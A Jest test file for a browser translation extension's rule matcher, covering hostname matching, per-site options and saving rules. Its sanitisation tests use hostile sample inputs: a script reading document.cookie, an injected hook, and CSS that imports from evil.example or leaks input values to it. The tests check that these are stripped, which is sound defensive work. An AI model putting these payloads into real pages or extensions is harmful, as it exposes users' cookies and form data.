import {
  checkRules,
  matchRule,
  saveRule,
  SAVE_RULE_DISABLED_ERROR,
  getSiteRuleState,
  pickSiteRuleValues,
  SITE_RULE_KEYS,
} from "./rules";
import {
  getDisabledSubRules,
  getRulesWithDefault,
  setRules,
  getSettingWithDefault,
} from "./storage";
import { COCOGO_ONLY_RULES, DEFAULT_RULE, GLOBLA_RULE } from "../config";
import { loadOrFetchSubRules } from "./subRules";
import { trySyncRules } from "./sync";
import { trySyncRulesPolyfill } from "./syncPolyfill";
import { kissLog } from "./log";
import { getDomainOptions } from "./url";

jest.mock("./storage", () => ({
  getRulesWithDefault: jest.fn(),
  setRules: jest.fn(),
  getDisabledSubRules: jest.fn(),
  getSettingWithDefault: jest.fn(),
}));

jest.mock("./subRules", () => ({
  loadOrFetchSubRules: jest.fn(),
}));

jest.mock("./sync", () => ({
  trySyncRules: jest.fn(),
}));

jest.mock("./syncPolyfill", () => ({
  trySyncRulesPolyfill: jest.fn(),
}));

jest.mock("./log", () => ({
  kissLog: jest.fn(),
  LogLevel: {
    INFO: { value: 3 },
  },
}));

describe("rules enabled state", () => {
  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
    loadOrFetchSubRules.mockResolvedValue([]);
  });

  test("matches legacy personal rules without enabled field", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: false,
      subrulesList: [],
    });

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe("article");
  });

  test("skips disabled personal rules and falls back to subscription rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        enabled: false,
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);
    loadOrFetchSubRules.mockResolvedValue([
      {
        pattern: "example.com",
        selector: ".sub-rule",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: [
        { url: "https://rules.example/main.json", selected: true },
      ],
    });

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe(".sub-rule");
  });

  test("skips disabled personal rules and falls back to global rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      {
        pattern: "example.com",
        enabled: false,
        selector: "article",
      },
      {
        pattern: "*",
        selector: "p",
        transOpen: "false",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: false,
      subrulesList: [],
    });

    expect(rule.pattern).toBe("*");
    expect(rule.selector).toBe("p");
  });

  test("normalizes enabled field when checking imported rules", () => {
    const rules = checkRules([
      {
        pattern: "disabled.example",
        enabled: false,
      },
      {
        pattern: "invalid.example",
        enabled: "false",
      },
      {
        pattern: "legacy.example",
      },
    ]);

    expect(rules).toEqual(
      expect.arrayContaining([
        expect.objectContaining({
          pattern: "disabled.example",
          enabled: false,
        }),
        expect.objectContaining({
          pattern: "invalid.example",
          enabled: true,
        }),
        expect.objectContaining({
          pattern: "legacy.example",
          enabled: true,
        }),
      ])
    );
  });
});

// 只寫網域的樣式只比對網址的主機名稱：網域出現在別的網站的路徑或查詢字串裡時不套用
// （以前搜尋結果頁 ?q=readnow.kobo.com 也會套用 Kobo 的規則、自動把那一頁送去翻譯）
describe("which part of the address a pattern is matched against", () => {
  const PERSONAL = { pattern: "readnow.kobo.com", selector: ".kobo-only" };

  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
    loadOrFetchSubRules.mockResolvedValue([]);
  });

  const matched = async (href, rules = [PERSONAL]) => {
    getRulesWithDefault.mockResolvedValue(rules);
    const rule = await matchRule(href, {
      injectRules: false,
      subrulesList: [],
    });
    return rule.pattern;
  };

  test.each([
    "https://www.google.com/search?q=readnow.kobo.com",
    "https://evil.example/readnow.kobo.com",
    "https://evil.example/page#readnow.kobo.com",
    "https://evil.example/?ref=https://readnow.kobo.com/",
  ])("a site-only pattern does not apply to %s", async (href) => {
    await expect(matched(href)).resolves.toBe(GLOBLA_RULE.pattern);
  });

  test.each([
    ["https://readnow.kobo.com/mobilehost/index.html", "readnow.kobo.com"],
    ["https://readnow.kobo.com/", "kobo.com"],
    ["https://en.wikipedia.org/wiki/Kobo", "*.wikipedia.org"],
    ["http://localhost:3000/book.html", "localhost:*"],
    ["http://localhost:3000/book.html", "localhost:3000"],
  ])("%s still matches %s", async (href, pattern) => {
    await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
  });

  test("a pattern with a path is still matched against the whole address", async () => {
    const pattern = "www.youtube.com/live_chat";
    await expect(
      matched("https://www.youtube.com/live_chat?v=1", [{ pattern }])
    ).resolves.toBe(pattern);
    await expect(
      matched("https://www.youtube.com/watch?v=1", [{ pattern }])
    ).resolves.toBe(GLOBLA_RULE.pattern);
  });

  test("addresses that are not http(s) are matched as a whole, as before", async () => {
    await expect(
      matched("file:///books/book.txt", [{ pattern: "*.txt" }])
    ).resolves.toBe("*.txt");
  });

  // 「一律翻譯這個網站」提供的選項（見 libs/url.js getDomainOptions）都只比對主機名稱
  test.each([
    ["https://a.b.c.example.com/", "*.*.c.example.com"],
    ["https://a.b.c.example.com/", "*.b.c.example.com"],
    ["http://192.168.1.1:8080/book.html", "192.168.1.1:8080"],
    ["http://192.168.1.1:8080/book.html", "192.168.1.1:*"],
    ["http://[::1]:8080/book.html", "[::1]:8080"],
    ["http://[::1]:8080/book.html", "[::1]:*"],
  ])("%s matches the site option %s", async (href, pattern) => {
    await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
  });

  test.each([
    ["https://www.google.com/search?q=a.b.c.example.com", "*.*.c.example.com"],
    ["https://evil.example/?u=http://192.168.1.1:8080/", "192.168.1.1:8080"],
    ["https://evil.example/?u=http://[::1]:8080/", "[::1]:8080"],
  ])("%s does not match the site option %s", async (href, pattern) => {
    await expect(matched(href, [{ pattern }])).resolves.toBe(
      GLOBLA_RULE.pattern
    );
  });

  // 面板給的每一個選項都要包含這一頁自己：不然按了說會自動翻譯，這一頁卻不會
  test.each([
    "https://example.com/a",
    "https://foo.example.com/a",
    "https://foo.bar.example.com/a",
    "https://a.b.c.example.com/a",
    "https://www.example.co.uk/a",
    "https://example.com.tw/a",
    "http://localhost:3000/a",
    "http://192.168.1.1:8080/a",
    "http://example.com:8080/a",
    "http://dev.example.com:8080/a",
    "http://nas/photos",
    "http://nas:8080/photos",
    // 結尾多一個點是同一個網站
    "https://www.example.com./a",
    "http://example.com.:8080/a",
    "http://nas./photos",
    "file:///C:/docs/article.txt",
  ])("%s is covered by every site option the panel offers", async (href) => {
    const options = getDomainOptions(href);
    expect(options.length).toBeGreaterThan(0);
    for (const pattern of options) {
      await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
    }
  });

  // 面板給的每一個選項也都不能包含名字裡只是含有同一串字的網站：選了「一律翻譯」，那些網站會跟著送出去
  test.each([
    [
      "https://example.com/a",
      ["https://myexample.com/", "https://example.com.tw/"],
    ],
    [
      "https://www.example.com/a",
      ["https://www.example.com.tw/", "https://www.myexample.com/"],
    ],
    ["http://localhost:3000/a", ["http://mylocalhost:3000/"]],
    // 結尾看不出有沒有寫完的，後面再接別的結尾一樣是別的網站
    [
      "https://notebooklm.google/",
      [
        "https://notebooklm.google.com/",
        "https://www.notebooklm.google.example/",
      ],
    ],
    [
      "http://192.168.1.1:8080/a",
      ["http://192.168.1.10:8080/", "http://192.168.1.1.example:8080/"],
    ],
    // 內網的主機名稱常常只有一個字
    [
      "http://nas/photos",
      ["https://www.nasa.gov/", "https://example.com/nas", "http://nas2/"],
    ],
    [
      "http://nas:8080/photos",
      ["https://www.nasa.gov/", "https://example.com/nas", "http://nas2:8080/"],
    ],
  ])(
    "no site option offered for %s covers sites that only look similar",
    async (href, others) => {
      for (const pattern of getDomainOptions(href)) {
        for (const other of others) {
          await expect(matched(other, [{ pattern }])).resolves.toBe(
            GLOBLA_RULE.pattern
          );
        }
      }
    }
  );

  test("a bare domain is offered once: it already covers its subdomains", async () => {
    expect(getDomainOptions("https://example.com/a")).toEqual(["example.com"]);
    await expect(
      matched("https://blog.example.com/a", [{ pattern: "example.com" }])
    ).resolves.toBe("example.com");
  });

  // *.com.tw 是全部的 .com.tw 網站：選了再按「一律翻譯」，別人的網站也會跟著自動翻譯
  test.each([
    ["https://example.com.tw/a", ["example.com.tw"]],
    ["https://example.co.jp/a", ["example.co.jp"]],
    [
      "http://example.org.uk:8080/a",
      ["example.org.uk:8080", "example.org.uk:*", "example.org.uk"],
    ],
    [
      "https://news.example.com.tw/a",
      ["news.example.com.tw", "*.example.com.tw"],
    ],
    ["https://foo.mil.tw/a", ["foo.mil.tw"]],
    // 不是每個國家都這樣分的
    ["https://foo.club.tw/a", ["foo.club.tw"]],
    ["https://foo.gr.jp/a", ["foo.gr.jp"]],
    ["https://foo.me.uk/a", ["foo.me.uk"]],
    ["https://www.foo.me.uk/a", ["www.foo.me.uk", "*.foo.me.uk"]],
    // 結尾像，其實是一般網站
    ["https://foo.com.example/a", ["foo.com.example", "*.com.example"]],
    ["https://foo.telecom.tw/a", ["foo.telecom.tw", "*.telecom.tw"]],
    ["https://foo.club.fr/a", ["foo.club.fr", "*.club.fr"]],
  ])("%s never offers a whole country suffix", (href, options) => {
    expect(getDomainOptions(href)).toEqual(options);
  });

  test("localhost is offered by name, a one-word intranet host by its address", () => {
    expect(getDomainOptions("http://localhost/a")).toEqual(["localhost"]);
    expect(getDomainOptions("http://nas/a")).toEqual(["http://nas/"]);
    expect(getDomainOptions("https://nas/a")).toEqual(["https://nas/"]);
    expect(getDomainOptions("http://nas:8080/a")).toEqual([
      "nas:8080",
      "nas:*",
    ]);
  });

  test("a trailing dot in the address is not part of the site", () => {
    expect(getDomainOptions("https://www.example.com./a")).toEqual(
      getDomainOptions("https://www.example.com/a")
    );
  });

  // 2.2.2 以前寫的規則：沒有斜線，但用 * 跨到路徑或查詢字串，升級後要照舊比對整串網址
  test.each([
    ["https://github.com/foo/bar/issues/1", "github.com*issues"],
    ["https://example.com/?lang=en", "example.com*lang"],
    ["https://example.com/docs/manual.pdf", "*.pdf"],
    ["https://example.com/page.html", "*.html"],
    ["https://shop.example.com/cart", "*example*cart"],
  ])(
    "an older pattern that reaches into the path still matches %s (%s)",
    async (href, pattern) => {
      await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
    }
  );

  // 沒有點也沒有連接埠的單字分不出是網域還是路徑裡的字：照 2.2.2 比對整串網址，舊規則升級後照常套用
  test.each([
    ["https://www.youtube.com/watch?v=abc", "watch"],
    ["https://github.com/foo/bar/issues/1", "issues"],
    ["https://example.com/epub/reader?id=1", "epub"],
    ["https://example.com/?format=pdf", "pdf"],
    ["http://nas/photos", "nas"],
  ])(
    "a single word without a dot still matches %s (%s), as in 2.2.2",
    async (href, pattern) => {
      await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
    }
  );

  // localhost 和帶連接埠的內網主機名一定是主機：仍只比對網域
  test.each([
    ["http://localhost/book.html", "localhost"],
    ["http://localhost:3000/book.html", "localhost"],
    ["http://nas:8080/book.html", "nas:8080"],
    ["http://nas:8080/book.html", "nas:*"],
  ])("%s matches the site option %s", async (href, pattern) => {
    await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
  });

  test.each([
    ["https://evil.example/?u=http://localhost:3000/", "localhost"],
    ["https://evil.example/?u=http://localhost:3000/", "localhost:*"],
    ["https://evil.example/?u=http://localhost:3000/", "localhost:3000"],
    ["https://evil.example/?u=http://nas:8080/", "nas:8080"],
    ["https://evil.example/?u=http://nas:8080/", "nas:*"],
  ])("%s does not match the site option %s", async (href, pattern) => {
    await expect(matched(href, [{ pattern }])).resolves.toBe(
      GLOBLA_RULE.pattern
    );
  });

  test("one site-only piece of a pattern list is enough", async () => {
    const pattern = "twitter.com, https://x.com";
    await expect(matched("https://x.com/home", [{ pattern }])).resolves.toBe(
      pattern
    );
    await expect(
      matched("https://twitter.com/home", [{ pattern }])
    ).resolves.toBe(pattern);
    await expect(
      matched("https://www.google.com/search?q=twitter.com", [{ pattern }])
    ).resolves.toBe(GLOBLA_RULE.pattern);
  });

  // 網域要一段一段比：在 x.com 打開「一律翻譯這個網站」，不能連 dropbox.com 都自動翻譯
  test.each([
    // 前面多了字
    ["https://www.dropbox.com/home", "x.com"],
    ["https://netflix.com/browse", "x.com"],
    ["https://myexample.com/a", "example.com"],
    ["https://my-example.com/a", "example.com"],
    ["https://blog.myexample.com/a", "example.com"],
    ["https://blog.myexample.com/a", "*.example.com"],
    ["http://myexample.com:8080/a", "example.com:*"],
    ["http://mylocalhost:3000/a", "localhost:3000"],
    ["http://mynas:8080/a", "nas:8080"],
    ["http://11.1.1.1/a", "1.1.1.1"],
    // 後面多了字
    ["https://www.example.com.tw/a", "example.com"],
    ["https://www.example.com.tw/a", "*.example.com"],
    ["https://www.example.com.proxy.example/a", "www.example.com"],
    ["https://example.com/a", "example.co"],
    ["https://example.community/a", "example.com"],
    // 只寫了前半段的分不出是不是寫完了，一律當成寫完了
    ["https://read.amazon.com/a", "read.amazon"],
    ["http://192.168.1.20/a", "192.168"],
    ["https://www.example.co.jp/a", "example.co"],
    ["https://www.example.org.tw/a", "example.org"],
    ["http://192.168.1.10/a", "192.168.1.1"],
    ["http://192.168.1.1:8080/a", "192.168.1.1:80"],
    ["https://localhost.example/a", "localhost"],
  ])(
    "%s does not match %s: the names only have some letters in common",
    async (href, pattern) => {
      await expect(matched(href, [{ pattern }])).resolves.toBe(
        GLOBLA_RULE.pattern
      );
    }
  );

  test.each([
    ["https://x.com/home", "x.com"],
    ["https://mobile.x.com/home", "x.com"],
    ["https://a.b.example.com/a", "*.example.com"],
    ["https://www.example.com.tw/a", "example.com.tw"],
    // 沒寫連接埠，就是每個連接埠都算
    ["http://app.example.com:8080/a", "example.com"],
    ["http://app.example.com:8080/a", "example.com:*"],
    ["http://app.localhost:3000/a", "localhost"],
    ["http://[::1]:8080/a", "[::1]"],
    // 結尾多一個點是同一個網站
    ["https://www.example.com./a", "example.com"],
    ["http://www.example.com.:8080/a", "*.example.com:8080"],
    // 整個內網、各國的 Amazon，寫成這樣才管得到
    ["http://192.168.1.20:8080/a", "*://192.168.*"],
    ["https://read.amazon.co.jp/a", "read.amazon.com, read.amazon.co.jp"],
  ])("%s still matches %s", async (href, pattern) => {
    await expect(matched(href, [{ pattern }])).resolves.toBe(pattern);
  });
});

describe("remote rule sanitisation", () => {
  const SUBS = [{ url: "https://rules.example/main.json", selected: true }];
  const scripted = {
    injectJs: "alert(document.cookie)",
    transStartHook: "() => {}",
    transEndHook: "() => {}",
    injectCss: "p { line-height: 1.8; }",
  };

  beforeEach(() => {
    jest.clearAllMocks();
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("strips executable fields from subscription rules but keeps their CSS", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      { pattern: "example.com", selector: ".sub-rule", ...scripted },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe(".sub-rule");
    expect(rule.injectJs).toBe("");
    expect(rule.transStartHook).toBe("");
    expect(rule.transEndHook).toBe("");
    expect(rule.injectCss).toBe(scripted.injectCss);
  });

  test("keeps scripts the user wrote in their own personal rules", async () => {
    getRulesWithDefault.mockResolvedValue([
      { pattern: "example.com", selector: "article", ...scripted },
      { pattern: "*", selector: "p" },
    ]);
    loadOrFetchSubRules.mockResolvedValue([]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectJs).toBe(scripted.injectJs);
    expect(rule.transStartHook).toBe(scripted.transStartHook);
  });

  // 🔒 訂閱規則的 CSS 會注入使用者造訪的網頁：可以排版，不能載入或外送任何資源
  test("subscription CSS keeps its declarations but cannot load external resources", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      {
        pattern: "example.com",
        injectCss: [
          '@import "https://evil.example/a.css";',
          ".title { -webkit-line-clamp: unset; max-height: none; }",
          'input[value^="a"] { background: url(https://evil.example/?v=a); }',
        ].join("\n"),
        selectStyle:
          "line-height: 1.8; background: url(https://evil.example/b);",
        textExtStyle: "color: red;",
      },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectCss).toBe(
      [
        "",
        ".title { -webkit-line-clamp: unset; max-height: none; }",
        'input[value^="a"] { background: none; }',
      ].join("\n")
    );
    expect(rule.selectStyle).toBe("line-height: 1.8; background: none;");
    expect(rule.textExtStyle).toBe("color: red;");
  });

  test("CSS in the user's own personal rules is not changed", async () => {
    const css = ".hero { background: url(https://cdn.example/bg.png); }";
    getRulesWithDefault.mockResolvedValue([
      { pattern: "example.com", injectCss: css },
      { pattern: "*", selector: "p" },
    ]);
    loadOrFetchSubRules.mockResolvedValue([]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.injectCss).toBe(css);
  });

  test("a personal rule cannot be overridden by scripts from a subscription", async () => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    loadOrFetchSubRules.mockResolvedValue([
      { pattern: "example.com", transStartHook: "() => ({ text: 'pwned' })" },
    ]);

    const rule = await matchRule("https://example.com/post", {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.transStartHook).toBe("");
  });
});

// 每個頁面（每個 frame）啟動都要比對規則：三個讀取同時開始，結果、優先順序與錯誤處理照舊
describe("matchRule reads personal rules, subscription rules and the disabled list together", () => {
  const HREF = "https://example.com/post";
  const SUB_URL = "https://rules.example/main.json";
  const SUBS = [{ url: SUB_URL, selected: true }];
  const PERSONAL = [
    { pattern: "example.com", selector: "article" },
    { pattern: "*", selector: "p", toLang: "ja" },
  ];
  const SUB_RULES = [
    { pattern: "example.com", selector: ".sub", transOnly: "true" },
  ];

  const deferred = () => {
    let resolve;
    let reject;
    const promise = new Promise((res, rej) => {
      resolve = res;
      reject = rej;
    });
    return { promise, resolve, reject };
  };

  beforeEach(() => {
    jest.clearAllMocks();
    getRulesWithDefault.mockResolvedValue(PERSONAL);
    loadOrFetchSubRules.mockResolvedValue(SUB_RULES);
    getDisabledSubRules.mockResolvedValue([]);
  });

  test("starts all three reads before any of them finishes; precedence is unchanged", async () => {
    const personal = deferred();
    const sub = deferred();
    const disabled = deferred();
    getRulesWithDefault.mockReturnValue(personal.promise);
    loadOrFetchSubRules.mockReturnValue(sub.promise);
    getDisabledSubRules.mockReturnValue(disabled.promise);

    const pending = matchRule(HREF, { injectRules: true, subrulesList: SUBS });

    expect(getRulesWithDefault).toHaveBeenCalledTimes(1);
    expect(loadOrFetchSubRules).toHaveBeenCalledWith(SUB_URL);
    expect(getDisabledSubRules).toHaveBeenCalledWith(SUB_URL);

    // 倒過來的順序回來，結果仍是個人規則 > 訂閱規則 > 全域規則
    disabled.resolve([]);
    sub.resolve(SUB_RULES);
    personal.resolve(PERSONAL);
    const rule = await pending;

    expect(rule.pattern).toBe("example.com");
    expect(rule.selector).toBe("article");
    expect(rule.transOnly).toBe("true");
    expect(rule.toLang).toBe("ja");
  });

  test("a subscription rule on the disabled list is still ignored", async () => {
    getDisabledSubRules.mockResolvedValue(["example.com"]);

    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe("article");
    expect(rule.transOnly).not.toBe("true");
  });

  test("a failed subscription read is logged once and falls back; a failed disabled list is then not logged", async () => {
    const err = new Error("subscription unavailable");
    loadOrFetchSubRules.mockRejectedValue(err);
    getDisabledSubRules.mockRejectedValue(new Error("disabled list broken"));
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);

    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.pattern).toBe("*");
    expect(rule.selector).toBe("p");
    expect(kissLog).toHaveBeenCalledTimes(1);
    expect(kissLog).toHaveBeenCalledWith("load injectRules", err);
  });

  test("a failed disabled list is logged and the matched subscription rule is kept", async () => {
    const err = new Error("disabled list broken");
    getDisabledSubRules.mockRejectedValue(err);
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);

    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe(".sub");
    expect(kissLog).toHaveBeenCalledTimes(1);
    expect(kissLog).toHaveBeenCalledWith("getDisabledSubRules", err);
  });

  test("a broken subscription list is logged and reads nothing remote", async () => {
    const rule = await matchRule(HREF, {
      injectRules: true,
      subrulesList: undefined,
    });

    expect(rule.selector).toBe("article");
    expect(loadOrFetchSubRules).not.toHaveBeenCalled();
    expect(getDisabledSubRules).not.toHaveBeenCalled();
    expect(kissLog).toHaveBeenCalledTimes(1);
    expect(kissLog.mock.calls[0][0]).toBe("load injectRules");
  });

  test("subscriptions are not read at all when they are turned off", async () => {
    const rule = await matchRule(HREF, {
      injectRules: false,
      subrulesList: SUBS,
    });

    expect(rule.selector).toBe("article");
    expect(loadOrFetchSubRules).not.toHaveBeenCalled();
    expect(getDisabledSubRules).not.toHaveBeenCalled();
  });

  test("a failed personal rules read still rejects, without logging the subscription", async () => {
    const err = new Error("storage unavailable");
    getRulesWithDefault.mockRejectedValue(err);
    loadOrFetchSubRules.mockRejectedValue(
      new Error("subscription unavailable")
    );

    await expect(
      matchRule(HREF, { injectRules: true, subrulesList: SUBS })
    ).rejects.toBe(err);
    expect(kissLog).not.toHaveBeenCalled();
  });
});

describe("saveRule cloud sync", () => {
  // 存規則改成「頁面網址 + 網域 + 要存的欄位」（見下方 saveRule from the Popup）
  const SAVE = {
    href: "https://example.com/a",
    pattern: "example.com",
    values: { transOpen: "true" },
  };

  beforeEach(() => {
    getRulesWithDefault.mockResolvedValue([{ pattern: "*", selector: "p" }]);
    setRules.mockResolvedValue(undefined);
    getSettingWithDefault.mockResolvedValue({
      injectRules: false,
      subrulesList: [],
    });
  });

  // rules.js 會被打包進 content.js，不能直接呼叫 sync.js（會連同 webdav 一起打包），
  // 預設改走 syncPolyfill：擴充功能前台請背景頁代為同步，油猴則在本地同步
  test("syncs through the cross-context entry after saving", async () => {
    await saveRule(SAVE);

    expect(setRules).toHaveBeenCalledTimes(1);
    expect(trySyncRulesPolyfill).toHaveBeenCalledTimes(1);
    expect(trySyncRules).not.toHaveBeenCalled();
  });

  test("the background passes its own sync function", async () => {
    const syncRules = jest.fn();

    await saveRule(SAVE, syncRules);

    expect(syncRules).toHaveBeenCalledTimes(1);
    expect(trySyncRulesPolyfill).not.toHaveBeenCalled();
  });

  test("syncs only after the rules are stored", async () => {
    const order = [];
    setRules.mockImplementation(async () => {
      order.push("setRules");
    });
    const syncRules = jest.fn(() => order.push("sync"));

    await saveRule(SAVE, syncRules);

    expect(order).toEqual(["setRules", "sync"]);
  });
});

// Popup／網頁面板的「記住本站設定」與「一律翻譯這個網站」都走 saveRule：
// 只存面板改得到的欄位、跟「沒有個人規則時會沿用的值」比、寫進這個網址實際套用的那條個人規則
describe("saveRule from the Popup", () => {
  const SUB_URL = "https://rules.example/sub.json";
  const SETTING = {
    injectRules: true,
    subrulesList: [{ url: SUB_URL, selected: true }],
  };
  const READER = "https://readnow.kobo.com/book/123";
  const STORE = "https://www.kobo.com/tw/zh/ebook/some-book";
  const NEWS = "https://news.example.com/a";
  // 內建的 Kobo 規則（ignoreSelector 用 + 追加），外加一條像 ON 訂閱源那樣把自動翻譯打開的規則
  const ON_RULE = { pattern: "news.example.com", transOpen: "true" };
  const SUB_RULES = [...COCOGO_ONLY_RULES, ON_RULE];
  const GLOBAL = Object.freeze({ ...GLOBLA_RULE });

  let stored;

  beforeEach(() => {
    jest.clearAllMocks();
    stored = [GLOBAL];
    getRulesWithDefault.mockImplementation(async () => stored);
    setRules.mockImplementation(async (rules) => {
      stored = rules;
    });
    getSettingWithDefault.mockResolvedValue(SETTING);
    loadOrFetchSubRules.mockResolvedValue(SUB_RULES);
    getDisabledSubRules.mockResolvedValue([]);
  });

  const personal = (rule) => Object.freeze({ ...DEFAULT_RULE, ...rule });

  test("stores only what the panel can change, so later fixes to the built-in Kobo rule still apply", async () => {
    // 面板手上是分頁裡合併後的整份規則，還帶著分頁當下的 isPlainText
    const merged = await matchRule(READER, SETTING);
    expect(merged.ignoreSelector).toContain("#root");

    await saveRule({
      href: READER,
      pattern: "readnow.kobo.com",
      values: { ...merged, transOnly: "true", isPlainText: true },
    });

    const [saved] = stored;
    expect(saved.pattern).toBe("readnow.kobo.com");
    // 選擇器、樣式都留給全域與內建規則，不凍結成個人規則
    [
      "selector",
      "keepSelector",
      "blockSelector",
      "rootsSelector",
      "ignoreSelector",
      "selectStyle",
      "terms",
    ].forEach((key) => expect(saved[key]).toBe(""));
    expect(saved.injectCss).toBeUndefined();
    expect(saved.isPlainText).toBeUndefined();
    // 改了的那一項才存，其他跟沿用值一樣的存成 *
    expect(saved.transOnly).toBe("true");
    ["apiSlug", "fromLang", "toLang", "textStyle", "transOpen"].forEach((key) =>
      expect(saved[key]).toBe("*")
    );
    // 每個 DEFAULT_RULE 欄位都在，設定頁的規則編輯器看到的形狀不變
    expect(Object.keys(saved)).toEqual(
      expect.arrayContaining(Object.keys(DEFAULT_RULE))
    );

    // 之後內建規則加了新的忽略項目：存過規則的網站也會套到
    loadOrFetchSubRules.mockResolvedValue([
      {
        ...COCOGO_ONLY_RULES[0],
        ignoreSelector: `${COCOGO_ONLY_RULES[0].ignoreSelector}, +.new-overlay`,
      },
      ...COCOGO_ONLY_RULES.slice(1),
    ]);
    const after = await matchRule(READER, SETTING);
    expect(after.ignoreSelector).toContain(".new-overlay");
    expect(after.ignoreSelector).toContain("#root");
    expect(after.transOnly).toBe("true");
  });

  test("a value that differs only from the subscription rule is kept, not turned into *", async () => {
    // *.kobo.com 的內建規則把自動掃描關掉；使用者打開（剛好等於全域值）後存檔
    expect((await matchRule(STORE, SETTING)).autoScan).toBe("false");

    await saveRule({
      href: STORE,
      pattern: "www.kobo.com",
      values: { autoScan: "true" },
    });

    expect(stored[0].autoScan).toBe("true");
    expect((await matchRule(STORE, SETTING)).autoScan).toBe("true");
  });

  test("turning translation off is kept on a site the subscription translates automatically", async () => {
    await saveRule({
      href: NEWS,
      pattern: "news.example.com",
      values: { transOpen: "false" },
    });

    expect(stored[0].transOpen).toBe("false");
    expect((await matchRule(NEWS, SETTING)).transOpen).toBe("false");
  });

  test("values equal to what the site inherits are stored as *", async () => {
    const merged = await matchRule(NEWS, SETTING);

    await saveRule({
      href: NEWS,
      pattern: "news.example.com",
      values: { ...merged, toLang: "ja" },
    });

    SITE_RULE_KEYS.forEach((key) =>
      expect(stored[0][key]).toBe(key === "toLang" ? "ja" : "*")
    );
  });

  // 整條都是沿用值的規則沒有任何作用，還會蓋住排在後面、範圍比較大的規則
  test("nothing to remember when every value is what the site inherits", async () => {
    const syncRules = jest.fn();
    const merged = await matchRule(NEWS, SETTING);

    const result = await saveRule(
      { href: NEWS, pattern: "news.example.com", values: merged },
      syncRules
    );

    expect(result).toEqual({ pattern: "news.example.com", removed: false });
    expect(setRules).not.toHaveBeenCalled();
    expect(syncRules).not.toHaveBeenCalled();
  });

  // 個人規則只套用第一條比對到的。以前新規則一律放最前面：在 Kobo 商店頁選 *.kobo.com 記住，
  // 書（readnow.kobo.com）原本那條「一律翻譯」就被蓋住，下次打開變回原文
  describe("remembering for a broader site", () => {
    const BOOK_RULE = {
      pattern: "readnow.kobo.com",
      transOpen: "true",
      transOnly: "true",
    };
    const patterns = () => stored.map((rule) => rule.pattern);
    const rememberWide = (href, values = { toLang: "ja" }) =>
      saveRule({ href, pattern: "*.kobo.com", values });

    test("a site inside it that already has its own rule keeps that rule", async () => {
      const book = personal(BOOK_RULE);
      stored = [book, GLOBAL];

      await rememberWide(STORE);

      expect(patterns()).toEqual(["readnow.kobo.com", "*.kobo.com", "*"]);
      expect(stored[0]).toBe(book);
      expect(await matchRule(READER, SETTING)).toMatchObject({
        transOpen: "true",
        transOnly: "true",
        toLang: GLOBAL.toLang,
      });
      expect((await matchRule(STORE, SETTING)).toLang).toBe("ja");
    });

    test("so does a rule the user wrote for several sites, one of them inside it", async () => {
      const written = personal({
        pattern: "news.example.com, readnow.kobo.com",
        transOpen: "true",
      });
      const other = personal({ pattern: "example.org" });
      stored = [other, written, GLOBAL];

      await rememberWide(STORE);

      expect(patterns()).toEqual([
        "example.org",
        "news.example.com, readnow.kobo.com",
        "*.kobo.com",
        "*",
      ]);
      expect((await matchRule(READER, SETTING)).transOpen).toBe("true");
    });

    test("from a site that has its own rule: both get the new values, only that site keeps translating automatically", async () => {
      const book = personal({ ...BOOK_RULE, terms: "Kobo=樂天" });
      stored = [book, GLOBAL];

      const result = await rememberWide(READER);

      expect(result).toEqual({ pattern: "*.kobo.com", removed: false });
      expect(stored).toEqual([
        { ...book, toLang: "ja" },
        { ...DEFAULT_RULE, pattern: "*.kobo.com", toLang: "ja" },
        GLOBAL,
      ]);
      expect((await matchRule(READER, SETTING)).toLang).toBe("ja");
      // 商店頁跟著換語言，但沒有開始自動翻譯
      expect(await matchRule(STORE, SETTING)).toMatchObject({
        toLang: "ja",
        transOpen: "false",
      });
    });

    test("no empty rule for the broader site when only this site's own rule has something to change", async () => {
      const book = personal(BOOK_RULE);
      stored = [book, GLOBAL];

      await rememberWide(READER, { transOnly: "false" });

      expect(stored).toEqual([{ ...book, transOnly: "*" }, GLOBAL]);
    });

